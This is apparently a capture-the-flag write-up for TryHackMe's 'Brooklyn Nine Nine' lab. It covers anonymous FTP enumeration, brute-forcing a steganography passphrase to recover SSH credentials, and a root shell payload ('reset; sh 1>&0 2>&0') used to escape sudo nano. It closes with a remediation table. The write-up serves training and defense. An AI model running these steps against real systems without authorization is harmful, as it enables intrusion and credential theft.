# Brooklyn Nine Nine — TryHackMe Writeup

**Platform:** TryHackMe
**Room:** Brooklyn Nine Nine
**Difficulty:** Easy
**Category:** Linux · Web · Steganography · Privilege Escalation
**Author:** Juan Carlos Sibrián ([@JuanPalaci](https://github.com/JuanPalaci))

---

## Table of Contents

1. [Overview](#overview)
2. [Reconnaissance](#reconnaissance)
3. [Enumeration](#enumeration)
4. [Initial Foothold — Steganography](#initial-foothold--steganography)
5. [User Flag](#user-flag)
6. [Privilege Escalation — GTFOBins (nano)](#privilege-escalation--gtfobins-nano)
7. [Root Flag](#root-flag)
8. [Lessons Learned](#lessons-learned)
9. [Remediation](#remediation)

---

## Overview

Brooklyn Nine Nine is a beginner-friendly Linux machine on TryHackMe that introduces several core penetration testing techniques: anonymous FTP enumeration, steganography, password cracking, and Linux privilege escalation through sudo misconfiguration on a text editor (GTFOBins).

The objective is to capture two flags:
- **User flag** — accessible after gaining shell as a low-privileged user
- **Root flag** — accessible after escalating privileges to root

---

## Reconnaissance

### Port Scanning

Initial scan to identify open ports and running services:

```bash
nmap -sC -sV -T4 <target-ip>
```

**Flags used:**
- `-sC` → Run default NSE scripts for service identification
- `-sV` → Service version detection
- `-T4` → Aggressive timing (faster scan)

**Results — open ports identified:**
- **21/tcp — FTP** (anonymous login allowed)
- **22/tcp — SSH** (OpenSSH)
- **80/tcp — HTTP** (Apache web server)

### Directory Enumeration

Brute-forcing web directories with Gobuster:

```bash
gobuster dir -u http://<target-ip> -w /usr/share/wordlists/dirb/common.txt
```

No interesting directories found beyond the index page, so the focus shifted to FTP and the web page source code.

---

## Enumeration

### FTP — Anonymous Access

The Nmap output indicated anonymous FTP login was allowed. Connecting with anonymous credentials:

```bash
ftp <target-ip>
# Name: anonymous
# Password: (blank)
ftp> ls
ftp> get note_to_jake.txt
ftp> bye
```

The downloaded note revealed that user **Jake** has a weak password. This suggested a possible brute-force attack against SSH, but instead of going down that path (which could violate Rules of Engagement in real engagements), I pivoted to enumerate the web server first.

> 💡 **Note:** In a real-world engagement, password brute-forcing typically requires explicit authorization. I attempted Hydra with the `rockyou.txt` wordlist on SSH for Jake, but did not find valid credentials.

### HTTP — Source Code Review

Inspecting the page source of the web server revealed an HTML comment hinting at steganography hidden inside an image on the site:

```html
<!-- Have you ever heard of steganography? -->
```

This was the key pivot.

---

## Initial Foothold — Steganography

### Downloading the Image

Saving the image hosted on the web server to local machine for analysis:

```bash
wget http://<target-ip>/<image-name>.jpg
```

### Steganography Tools Tried

I tested several common steganography extraction tools:

```bash
binwalk <image>.jpg          # No useful results
steghide info <image>.jpg    # Required passphrase, no obvious one
exiftool <image>.jpg         # Metadata, but nothing useful
```

### Success with Stegcracker

Since `steghide` required a passphrase, I used **stegcracker** with `rockyou.txt` to brute-force the steganography password:

```bash
stegcracker <image>.jpg /usr/share/wordlists/rockyou.txt
```

This successfully cracked the steghide passphrase and extracted a hidden file. Listing the extracted contents:

```bash
ls
# Output: brooklyn99.txt
cat brooklyn99.txt
```

The file contained credentials for user **Holt** (SSH password).

---

## User Flag

### SSH Login

```bash
ssh holt@<target-ip>
# Password: <recovered from steganography>
```

Once logged in as `holt`, the user flag was located in the home directory:

```bash
cat user.txt
```

---

## Privilege Escalation — GTFOBins (nano)

### Checking sudo Permissions

```bash
sudo -l
```

**Output:**
```
User holt may run the following commands on <hostname>:
    (ALL) NOPASSWD: /bin/nano
```

This is a classic privilege escalation vector: **nano** running as root without password prompt. According to [GTFOBins](https://gtfobins.github.io/gtfobins/nano/), nano can be abused to escape into a shell when it runs with elevated privileges.

### Escaping to Root Shell via nano

Step-by-step exploitation:

```bash
sudo nano
```

Once inside nano, the escape sequence is:

1. Press `Ctrl + R` (Read File option)
2. Press `Ctrl + X` (Execute Command option)
3. Type the following payload:

```
reset; sh 1>&0 2>&0
```

4. Press `Enter`

This drops into a shell running as root.

### Verifying Root Access

```bash
whoami
# Output: root
```

---

## Root Flag

```bash
cd /root
ls
cat root.txt
```

Root flag captured.

---

## Lessons Learned

This room reinforced several important concepts:

1. **Anonymous FTP is still common** in misconfigured environments — always check.
2. **Source code review** of web pages can reveal subtle hints that automated scanners miss (HTML comments, JavaScript variables, hidden form fields).
3. **Steganography is an underused vector** in beginner-friendly CTFs but appears in OSINT and real-world data exfiltration scenarios.
4. **GTFOBins should be the first reference** for Linux privilege escalation when `sudo -l` reveals an unusual binary with NOPASSWD.
5. **Methodology over tools:** I tested multiple steganography tools before finding the right one. Documenting failed attempts is as valuable as documenting successful ones.

---

## Remediation

If this were a real-world engagement, my report would include the following recommendations to the client:

| Finding | Severity | Remediation |
|---|---|---|
| Anonymous FTP enabled | High | Disable anonymous FTP. If FTP is required, enforce authentication and use SFTP/FTPS for encryption. |
| Sensitive file (`note_to_jake.txt`) exposed via FTP | High | Remove sensitive files from public-accessible storage. Implement access controls. |
| Steganography-hidden credentials on web server | Critical | Never embed credentials in any public-facing asset, even steganographically. Rotate the exposed credentials. |
| Weak password on user account (recoverable via wordlist) | High | Enforce strong password policy (length, complexity, rotation). Use MFA where possible. |
| `nano` configured with `NOPASSWD` in sudoers | Critical | Remove unnecessary NOPASSWD entries. If a user must edit files as root, use `sudoedit` or restrict to specific files via `Cmnd_Alias`. |

---

## References

- [TryHackMe — Brooklyn Nine Nine Room](https://tryhackme.com/room/brooklynninenine)
- [GTFOBins — nano](https://gtfobins.github.io/gtfobins/nano/)
- [Stegcracker — GitHub](https://github.com/Paradoxis/StegCracker)
- [OWASP — Anonymous FTP risks](https://owasp.org/)

---

*This writeup is based on personal lab notes taken during the engagement. Screenshots and exact tool outputs were not captured during the original session; commands shown are accurate and reproducible.*